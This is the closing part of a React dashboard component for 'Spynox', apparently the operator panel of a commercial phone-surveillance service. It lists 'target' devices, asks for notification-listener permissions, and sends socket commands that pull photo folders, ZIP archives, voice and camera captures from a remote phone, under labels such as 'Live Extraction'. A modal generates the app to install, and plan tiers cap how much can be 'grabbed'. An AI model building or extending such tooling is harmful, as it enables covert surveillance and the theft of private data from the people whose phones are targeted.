                            const dev = devicesRef.current.find(d => String(d.deviceId || d.id || d._id || '') === String(selectedDeviceId || ''));
                            setPermissionModal({
                                isOpen: true,
                                deviceName: dev ? getCleanDeviceName(dev) : 'Target Device',
                                permissionKey: 'notifications',
                                permissionLabel: 'Notification Listener'
                            });
                        }}
                        onClearAll={() => {
                            if (!requireConnectedDevice(() => {})) return;
                            setNotifications([]);
                            try { localStorage.removeItem('galleryeye_notifications'); } catch {}
                            const userUuid = session?.user?.uuid;
                            if (userUuid) {
                                const url = `${BACKEND_URL}/api/notifications/${userUuid}` + 
                                    (selectedDeviceId ? `?deviceId=${selectedDeviceId}` : '');
                                fetch(url, { method: 'DELETE' }).catch(() => {});
                            }
                        }}
                    />
                );
            }
            default:
                return null;
        }
    };

    return (
        <div className="flex w-full h-full min-h-screen bg-base text-fg-1 overflow-hidden relative">
            {/* Navigation */}
            <AppNavigation 
                devices={activeDevices}
                blockedDevices={blockedDevices}
                maxDevices={planLimits.maxDevices}
                selectedDeviceId={selectedDeviceId}
                setSelectedDeviceId={setSelectedDeviceId}
                selectedTool={selectedTool}
                setSelectedTool={setSelectedTool as any}
                userPlan={userPlan as any}
                setShowPlansModal={setShowPlansModal}
                handleSignOut={handleSignOut}
                onOpenAppModal={() => setShowAppModal(true)}
                onDeleteDevice={handleDeleteDevice}
                onBlockDevice={handleBlockDevice}
                onRenameDevice={handleRenameDevice}
                user={session?.user}
                openDropdownProp={navDropdown}
                setOpenDropdownProp={setNavDropdown}
                socket={socket}
                userUuid={session?.user?.uuid || ''}
                onLockedToolClick={(feature, reqPlan) => showUpgradePrompt(feature, reqPlan)}
            />

            {/* Main Content Area */}
            <main ref={mainRef} className="flex-1 h-full w-full relative pt-24 sm:pt-28 pb-8 overflow-y-auto no-scrollbar">
                <ViewTransition viewKey={selectedTool || 'dashboard'} className="h-full">
                    {!selectedTool && (
                        <TelemetryCards
                            devices={activeDevices}
                            imagesCount={images.length}
                            userPlan={userPlan}
                            isSocketConnected={Boolean(socket && socket.connected)}
                            navDropdown={navDropdown}
                            setNavDropdown={setNavDropdown}
                            onOpenGallery={() => {
                                if (typeof window !== 'undefined') {
                                    window.history.pushState({ tool: 'gallery' }, '', '/gallery');
                                }
                                setSelectedTool('gallery');
                            }}
                            onOpenPlansModal={() => setShowPlansModal(true)}
                            onOpenAppModal={() => setShowAppModal(true)}
                            onSelectTool={(tool: string) => {
                                if (typeof window !== 'undefined') {
                                    window.history.pushState({ tool }, '', `/${tool}`);
                                }
                                setSelectedTool(tool as any);
                            }}
                            getPlanLimits={getPlanLimits}
                        />
                    )}

                    {selectedTool === 'gallery' && (
                        <div className="px-4 md:px-8 h-full">
                            <GalleryView 
                                images={images}
                                totalMediaCount={totalMediaCount}
                                activeTab={activeTab}
                                setActiveTab={setActiveTab}
                                isSelectionMode={isSelectionMode}
                                setIsSelectionMode={setIsSelectionMode}
                                selectedItems={selectedItems}
                                toggleSelection={toggleSelection}
                                selectAll={selectAll}
                                handleBulkDownload={downloadSelected}
                                handleBulkDelete={deleteSelected}
                                onDownloadAll={downloadAllGalleryMedia}
                                isDownloading={isDownloading}
                                isDeleting={isDeleting}
                                setPreviewItem={setPreviewItem}
                                onQuickDownload={(item: any) => {
                                    const ext = item.resource_type === 'video' ? 'mp4' : item.resource_type === 'zip' ? 'zip' : 'jpg';
                                    downloadSingle(item.url, item.name || `spynox_media_${Date.now()}.${ext}`);
                                }}
                                downloadingUrl={downloadingUrl}
                                galleryLoaderRef={galleryLoaderRef}
                                isLoadingMore={isLoadingMore}
                                galleryHasMore={galleryHasMore}
                                handleLoadMore={handleLoadMore}
                                
                                // Folder Props
                                folders={folders}
                                fetchFolders={fetchFolders}
                                isFetchingFolders={isFetchingFolders}
                                selectedDeviceId={selectedDeviceId}
                                setSyncOptionsFolder={setSyncOptionsFolder}
                                setShowSyncOptionsModal={setShowSyncOptionsModal}
                            />
                        </div>
                    )}

                    {selectedTool && selectedTool !== 'gallery' && (
                        <div className="px-4 md:px-8 max-w-7xl mx-auto h-full">
                            {renderTool()}
                        </div>
                    )}
                </ViewTransition>
            </main>

            {/* Modals */}
            <QuickTutorial isOpen={showQuickTutorial} onClose={() => setShowQuickTutorial(false)} />
            <AppGenerationModal isOpen={showAppModal} onClose={() => setShowAppModal(false)} uuid={userUuid} socket={socket} userPlan={userPlan} onUpgrade={(feature?: string, requiredPlan?: string) => { 
                if (feature && requiredPlan) {
                    const mapped = requiredPlan === 'enterprise' ? 'enterprise' : 'premium';
                    showUpgradePrompt(feature, mapped);
                } else {
                    setShowAppModal(false); 
                    setShowPlansModal(true); 
                }
            }} />
            {selectedTool !== 'wavoice' && <WhatsAppButton />}
            <PlansModal isOpen={showPlansModal} onClose={() => setShowPlansModal(false)} currentPlan={userPlan as any} userEmail={session?.user?.email || ''} userUuid={userUuid} />
            <UpgradeModal isOpen={showUpgradeModal} onClose={() => setShowUpgradeModal(false)} feature={upgradeFeature} requiredPlan={requiredPlan} onViewPlans={() => { setShowUpgradeModal(false); setShowPlansModal(true); }} />
            
            <SyncOptionsModal
                isOpen={showSyncOptionsModal}
                onClose={() => setShowSyncOptionsModal(false)}
                folder={syncOptionsFolder}
                userPlan={userPlan as any}
                currentGrabbedCount={(() => {
                    const currentId = selectedDeviceIdRef.current || selectedDeviceId;
                    const dev = devices.find(d => {
                        const id = String(d.deviceId || d.id || d._id || '');
                        return id === String(currentId);
                    });
                    return dev?.totalGrabbedCount || 0;
                })()}
                maxAllowedQuota={planLimits.photos}
                onSync={(mediaType, count, method) => {
                    const effectiveTarget = selectedDeviceIdRef.current || selectedDeviceId || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
                    if (method === 'oneByOne') {
                        isSyncCanceledRef.current = false;
                        setIsStartingSync(true);
                        setUploadProgress({ uploaded: 0, total: count === 'all' ? syncOptionsFolder?.count || 0 : count, speed: '', eta: '' });
                        socket?.emit('trigger_sync', {
                            uuid: userUuid,
                            targetDeviceId: effectiveTarget,
                            folderName: syncOptionsFolder.name,
                            count,
                            mediaType
                        });
                    } else if (method === 'zip') {
                        setZipProgress({ mode: 'sync', stage: 'creating', current: 0, total: count === 'all' ? syncOptionsFolder.count : count, bytesReceived: 0, speedBps: 0, fileCount: count === 'all' ? syncOptionsFolder.count : count, url: '', error: '' });
                        setShowZipProgressModal(true);
                        socket?.emit('trigger_zip', {
                            uuid: userUuid,
                            targetDeviceId: effectiveTarget,
                            folderName: syncOptionsFolder.name,
                            mediaType,
                            count
                        });
                    }
                }}
                onUpgrade={() => setShowPlansModal(true)}
            />

            <ConfirmDeleteModal
                isOpen={showDeleteConfirm}
                onClose={() => setShowDeleteConfirm(false)}
                onConfirm={confirmDelete}
                itemCount={selectedItems.size}
            />

            <ZipProgressModal
                isOpen={showZipProgressModal}
                onClose={() => setShowZipProgressModal(false)}
                mode={zipProgress.mode}
                stage={zipProgress.stage}
                current={zipProgress.current}
                total={zipProgress.total}
                bytesReceived={zipProgress.bytesReceived}
                speedBps={zipProgress.speedBps}
                fileCount={zipProgress.fileCount}
                folderName={syncOptionsFolder?.name || ''}
                downloadUrl={zipProgress.url}
                error={zipProgress.error}
                onCancel={() => {
                    if (zipProgress.mode === 'download') {
                        try { zipAbortRef.current?.abort(); } catch {}
                        zipAbortRef.current = null;
                        setIsDownloading(false);
                    } else {
                        const effectiveTarget = selectedDeviceIdRef.current || selectedDeviceId || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
                        socket?.emit('cancel_zip', { uuid: userUuid, targetDeviceId: effectiveTarget });
                    }
                }}
            />

            <CustomAlertModal
                isOpen={showCustomAlert}
                onClose={() => setShowCustomAlert(false)}
                title={alertData.title}
                message={alertData.message}
                type={alertData.type}
            />

            {/* Tactile Claymorphic Device Status & Hardware Permission Modals */}
            <DeviceOfflineModal
                isOpen={offlineModal.isOpen}
                onClose={() => setOfflineModal(prev => ({ ...prev, isOpen: false }))}
                deviceName={offlineModal.deviceName}
                actionName={offlineModal.actionName}
            />

            <DevicePermissionModal
                isOpen={permissionModal.isOpen}
                onClose={() => setPermissionModal(prev => ({ ...prev, isOpen: false }))}
                deviceName={permissionModal.deviceName}
                permissionKey={permissionModal.permissionKey}
                permissionLabel={permissionModal.permissionLabel}
                onProbePermissions={handleProbePermissionsInModal}
                isProbing={isCheckingPermissions}
            />

            {deleteConfirmation.isOpen && (
                <div className="fixed inset-0 z-[600] flex items-center justify-center p-4 bg-black/80 backdrop-blur-sm animate-in fade-in duration-200">
                    <div className="bg-[#0a0a0c] border border-white/10 rounded-3xl p-6 max-w-sm w-full shadow-2xl animate-in zoom-in-95 duration-200">
                        <div className="w-12 h-12 rounded-full bg-red-500/20 flex items-center justify-center border border-red-500/30 mb-4 mx-auto">
                            <Trash2 size={24} className="text-red-500" />
                        </div>
                        <h3 className="text-xl font-bold text-white text-center mb-2">Delete Media?</h3>
                        <p className="text-sm text-white/60 text-center mb-6">
                            Are you sure you want to delete {deleteConfirmation.ids.length === 1 ? 'this item' : `these ${deleteConfirmation.ids.length} items`}? This action cannot be undone.
                        </p>
                        <div className="flex items-center gap-3">
                            <button 
                                onClick={() => setDeleteConfirmation({ isOpen: false, ids: [] })}
                                className="flex-1 py-3 px-4 rounded-xl font-bold text-sm text-white/70 bg-white/5 hover:bg-white/10 transition-colors"
                            >
                                Cancel
                            </button>
                            <button 
                                onClick={() => {
                                    setImages(prev => prev.filter((i: any) => !deleteConfirmation.ids.includes(i.id)));
                                    setCapturedMedia(prev => prev.filter((i: any) => !deleteConfirmation.ids.includes(i.id)));
                                    setCapturedVoice(prev => {
                                        const updated = prev.filter((i: any) => !deleteConfirmation.ids.includes(i.id));
                                        const targetDevId = selectedDeviceIdRef.current || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
                                        const uuid = (session?.user as any)?.uuid;
                                        if (typeof window !== 'undefined' && targetDevId && uuid) {
                                            try { localStorage.setItem(`gallery_voice_${uuid}_${targetDevId}`, JSON.stringify(updated.slice(0, 100))); } catch { }
                                        }
                                        return updated;
                                    });
                                    fetch(`${BACKEND_URL}/delete`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ ids: deleteConfirmation.ids }) }).catch(()=>null);
                                    setDeleteConfirmation({ isOpen: false, ids: [] });
                                    setIsCameraSelectMode(false);
                                    setCameraSelectedItems(new Set());
                                }}
                                className="flex-1 py-3 px-4 rounded-xl font-bold text-sm text-white bg-red-500 hover:bg-red-600 transition-colors shadow-[0_0_15px_rgba(239,68,68,0.3)]"
                            >
                                Delete
                            </button>
                        </div>
                    </div>
                </div>
            )}

            <AnimatePresence>
                {(uploadProgress || isStartingSync) && (
                    <div className="fixed inset-0 z-[600] flex items-center justify-center p-4 bg-black/85 backdrop-blur-xl animate-in fade-in duration-150">
                        <motion.div 
                            initial={{ opacity: 0, scale: 0.95, y: 15 }}
                            animate={{ opacity: 1, scale: 1, y: 0 }}
                            exit={{ opacity: 0, scale: 0.95, y: 15 }}
                            className="clay-card relative w-full max-w-sm p-6 sm:p-8 rounded-[2rem] border border-white/10 shadow-[0_25px_60px_rgba(0,0,0,0.95)] text-center overflow-hidden"
                        >
                            <div className="relative z-10 flex flex-col items-center">
                                <div className="clay-icon-pod w-20 h-20 rounded-3xl flex items-center justify-center shadow-[0_0_30px_rgba(249,115,22,0.3)] mb-4 relative">
                                    <SpynoxSpinner size="xl" tone="orange" />
                                    <ImageIcon className="absolute w-6 h-6 text-orange-400 pointer-events-none" />
                                </div>
                                
                                <h3 className="font-display text-[16px] sm:text-lg font-bold text-white uppercase tracking-wider mb-1">
                                    Syncing Stream
                                </h3>
                                <p className="text-xs text-white/40 font-mono mb-5">
                                    {uploadProgress ? `Transferring item ${uploadProgress.uploaded} of ${uploadProgress.total}` : 'Connecting to endpoint...'}
                                </p>

                                {/* Progress HUD */}
                                <div className="w-full space-y-2 mb-6">
                                    <div className="w-full h-2.5 bg-black/60 rounded-full overflow-hidden border border-white/5 p-0.5 shadow-inner">
                                        <div 
                                            className="h-full bg-gradient-to-r from-orange-500 to-amber-400 rounded-full transition-all duration-300 shadow-[0_0_10px_#f97316]" 
                                            style={{ width: uploadProgress ? `${Math.max((uploadProgress.uploaded / uploadProgress.total) * 100, 6)}%` : '6%' }} 
                                        />
                                    </div>
                                    <div className="flex justify-between items-center text-[10px] font-mono text-white/40 px-1">
                                        <span>Live Extraction</span>
                                        <span className="text-orange-300 font-bold">
                                            {uploadProgress ? `${Math.round((uploadProgress.uploaded / uploadProgress.total) * 100)}%` : '0%'}
                                        </span>
                                    </div>
                                </div>

                                <button 
                                    type="button"
                                    onClick={() => {
                                        isSyncCanceledRef.current = true;
                                        const effectiveTarget = selectedDeviceIdRef.current || selectedDeviceId || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
                                        socket?.emit('cancel_sync', { uuid: userUuid, targetDeviceId: effectiveTarget });
                                        setUploadProgress(null);
                                        setIsStartingSync(false);
                                    }}
                                    className="clay-card-error w-full py-2.5 rounded-xl font-bold text-xs text-red-400 hover:text-white transition-colors cursor-pointer"
                                >
                                    Cancel Extraction
                                </button>
                            </div>
                        </motion.div>
                    </div>
                )}
            </AnimatePresence>

            <AnimatePresence>
                {previewItem && (
                    <motion.div
                        initial={{ opacity: 0 }}
                        animate={{ opacity: 1 }}
                        exit={{ opacity: 0 }}
                        transition={{ duration: 0.18 }}
                        className="fixed inset-0 z-[600] bg-black/92 flex items-center justify-center p-3 sm:p-6"
                        onClick={() => setPreviewItem(null)}
                    >
                        <motion.div
                            initial={{ opacity: 0, scale: 0.94, y: 12 }}
                            animate={{ opacity: 1, scale: 1, y: 0 }}
                            exit={{ opacity: 0, scale: 0.95, y: 8 }}
                            transition={{ duration: 0.22, ease: [0.22, 1, 0.36, 1] }}
                            className="relative max-w-5xl w-full h-full max-h-[90vh] flex items-center justify-center"
                            onClick={(e) => e.stopPropagation()}
                        >
                            {previewItem.resource_type === 'video' ? (
                                <div className="clay-card p-2 sm:p-3 rounded-3xl max-w-full max-h-full overflow-hidden shadow-[0_25px_60px_rgba(0,0,0,0.95)] relative min-w-[240px] min-h-[180px] flex items-center justify-center">
                                    {!previewLoaded && (
                                        <div className="absolute inset-0 flex items-center justify-center bg-black/50 rounded-2xl pointer-events-none">
                                            <Loader2 className="w-7 h-7 text-orange-400 animate-spin" />
                                        </div>
                                    )}
                                    <video
                                        src={previewItem.url}
                                        controls
                                        autoPlay
                                        onLoadedData={() => setPreviewLoaded(true)}
                                        className="max-w-full max-h-[80vh] rounded-2xl bg-black"
                                    />
                                </div>
                            ) : previewItem.resource_type === 'zip' ? (
                                <div className="clay-card flex flex-col items-center justify-center p-8 sm:p-10 rounded-[2rem] border border-white/10 shadow-[0_25px_60px_rgba(0,0,0,0.95)] max-w-sm w-full mx-4 text-center">
                                    <div className="clay-icon-pod w-20 h-20 rounded-3xl flex items-center justify-center mb-5 shadow-[0_0_30px_rgba(249,115,22,0.3)]">
                                        <Folder className="w-10 h-10 text-orange-400" />
                                    </div>
                                    <h3 className="font-display text-[16px] sm:text-lg font-bold text-white truncate w-full mb-1">{previewItem.name || 'Archive.zip'}</h3>
                                    <p className="text-xs text-white/40 font-mono mb-6">Compressed encrypted media archive package.</p>
                                    <button 
                                        type="button"
                                        disabled={downloadingUrl === previewItem.url}
                                        onClick={() => {
                                            const filename = previewItem.name || 'archive.zip';
                                            downloadSingle(previewItem.url, filename);
                                        }}
                                        className="clay-cta-button w-full py-3.5 rounded-2xl font-black text-xs uppercase tracking-widest flex items-center justify-center gap-2 shadow-[0_8px_24px_rgba(249,115,22,0.5)] transition-transform hover:scale-105 active:scale-95 cursor-pointer disabled:opacity-70"
                                    >
                                        {downloadingUrl === previewItem.url ? (
                                            <><Loader2 className="w-4 h-4 animate-spin" /> Downloading...</>
                                        ) : (
                                            <><Download className="w-4 h-4" /> Download ZIP</>
                                        )}
                                    </button>
                                </div>
                            ) : (
                                <div className="clay-card p-2 sm:p-3 rounded-3xl max-w-full max-h-full overflow-hidden shadow-[0_25px_60px_rgba(0,0,0,0.95)] flex items-center justify-center relative min-w-[200px] min-h-[200px]">
                                    {!previewLoaded && (
                                        <div className="absolute inset-0 flex items-center justify-center bg-black/40 rounded-2xl pointer-events-none">
                                            <Loader2 className="w-7 h-7 text-orange-400 animate-spin" />
                                        </div>
                                    )}
                                    <img
                                        src={previewItem.url}
                                        alt="Preview"
                                        onLoad={() => setPreviewLoaded(true)}
                                        className={`max-w-full max-h-[80vh] object-contain rounded-2xl transition-opacity duration-200 ${previewLoaded ? 'opacity-100' : 'opacity-0'}`}
                                    />
                                </div>
                            )}
                            
                            {/* Floating Action Controls */}
                            <div className="absolute top-2 right-2 sm:top-4 sm:right-4 flex items-center gap-2 z-20">
                                <button 
                                    type="button"
                                    disabled={downloadingUrl === previewItem.url}
                                    onClick={() => {
                                        const filename = previewItem.name || (previewItem.resource_type === 'video' ? 'video.mp4' : 'image.jpg');
                                        downloadSingle(previewItem.url, filename);
                                    }}
                                    className="clay-button-sm w-10 h-10 rounded-xl flex items-center justify-center text-white/85 hover:text-orange-300 transition-colors cursor-pointer disabled:opacity-60"
                                    title="Download Media"
                                >
                                    {downloadingUrl === previewItem.url ? (
                                        <Loader2 size={17} className="animate-spin text-orange-400" />
                                    ) : (
                                        <Download size={18} />
                                    )}
                                </button>
                                <button 
                                    type="button"
                                    onClick={() => setPreviewItem(null)} 
                                    className="clay-button-sm w-10 h-10 rounded-xl flex items-center justify-center text-white/85 hover:text-white transition-colors cursor-pointer"
                                    title="Close Preview (Esc)"
                                >
                                    <X size={18} />
                                </button>
                            </div>
                        </motion.div>
                    </motion.div>
                )}
            </AnimatePresence>

            {/* Sleek Obsidian Dynamic Status Pill (Device Online Toast) */}
            <AnimatePresence>
                {deviceToast && (
                    <motion.div
                        initial={{ opacity: 0, y: -24, scale: 0.92 }}
                        animate={{ opacity: 1, y: 0, scale: 1 }}
                        exit={{ opacity: 0, y: -18, scale: 0.94 }}
                        transition={{ duration: 0.22, ease: [0.22, 1, 0.36, 1] }}
                        className="fixed top-[72px] left-1/2 -translate-x-1/2 sm:left-auto sm:translate-x-0 sm:right-6 z-[400] w-[calc(100vw-2rem)] sm:w-auto max-w-sm rounded-2xl bg-[#0e1015]/95 border border-emerald-500/35 shadow-[0_18px_50px_rgba(0,0,0,0.92),0_0_24px_rgba(16,185,129,0.12)] overflow-hidden"
                    >
                        <div className="flex items-center gap-3 px-3.5 py-2.5">
                            <div className="relative w-9 h-9 rounded-xl bg-emerald-500/12 border border-emerald-500/35 flex items-center justify-center shrink-0">
                                <Smartphone size={16} className="text-emerald-400" />
                                <span className="absolute -top-0.5 -right-0.5 w-2.5 h-2.5 rounded-full bg-emerald-400 border-2 border-[#0e1015] shadow-[0_0_8px_#10b981] animate-pulse" />
                            </div>
                            <div className="min-w-0 flex-1">
                                <span className="text-xs font-display font-bold text-white block truncate max-w-[190px]">
                                    {deviceToast.name}
                                </span>
                                <span className="text-[10px] text-emerald-400 font-mono font-bold uppercase tracking-wider block truncate">
                                    {deviceToast.message}
                                </span>
                            </div>
                            <button
                                type="button"
                                onClick={() => setDeviceToast(null)}
                                className="w-7 h-7 rounded-lg bg-white/[0.04] hover:bg-white/[0.1] text-white/45 hover:text-white flex items-center justify-center transition-colors shrink-0 cursor-pointer"
                                title="Dismiss"
                            >
                                <X size={13} />
                            </button>
                        </div>
                        <motion.div
                            key={`${deviceToast.name}-${deviceToast.message}`}
                            initial={{ scaleX: 1 }}
                            animate={{ scaleX: 0 }}
                            transition={{ duration: 4, ease: 'linear' }}
                            className="h-[2px] w-full bg-gradient-to-r from-emerald-500 via-teal-400 to-emerald-500 origin-left"
                        />
                    </motion.div>
                )}
            </AnimatePresence>

            {/* Clean Full-Screen Spynox Logout Loading Overlay */}
            <AnimatePresence>
                {isSigningOut && (
                    <motion.div
                        initial={{ opacity: 0 }}
                        animate={{ opacity: 1 }}
                        exit={{ opacity: 0 }}
                        transition={{ duration: 0.2, ease: [0.22, 1, 0.36, 1] }}
                        className="fixed inset-0 z-[10050] bg-[#131417]/95 backdrop-blur-md flex items-center justify-center"
                    >
                        <motion.div
                            initial={{ scale: 0.94, opacity: 0 }}
                            animate={{ scale: 1, opacity: 1 }}
                            transition={{ duration: 0.22, ease: [0.16, 1, 0.3, 1] }}
                            className="flex flex-col items-center gap-4"
                        >
                            <div className="relative w-16 h-16 flex items-center justify-center">
                                <div className="absolute inset-0 rounded-full bg-orange-500/20 blur-xl animate-pulse" />
                                <div
                                    className="absolute inset-0 rounded-full animate-spin"
                                    style={{
                                        animationDuration: '0.85s',
                                        background: 'conic-gradient(from 0deg, transparent 0deg, transparent 220deg, #f97316 320deg, #fbbf24 360deg)',
                                        WebkitMask: 'radial-gradient(farthest-side, transparent calc(100% - 2.5px), #000 calc(100% - 2px))',
                                        mask: 'radial-gradient(farthest-side, transparent calc(100% - 2.5px), #000 calc(100% - 2px))',
                                    }}
                                />
                                <div className="w-11 h-11 rounded-2xl bg-[#18191e] border border-white/[0.08] p-2 flex items-center justify-center shadow-lg">
                                    <Image
                                        src="/spynox-logo.png"
                                        alt="Spynox"
                                        width={28}
                                        height={28}
                                        className="w-full h-full object-contain"
                                    />
                                </div>
                            </div>
                            <div className="text-center space-y-1">
                                <p className="text-xs font-mono font-bold tracking-[0.2em] uppercase text-white">
                                    Signing Out
                                </p>
                                <p className="text-[11px] font-mono text-white/45">
                                    Clearing session securely...
                                </p>
                            </div>
                        </motion.div>
                    </motion.div>
                )}
            </AnimatePresence>
        </div>
    );
}
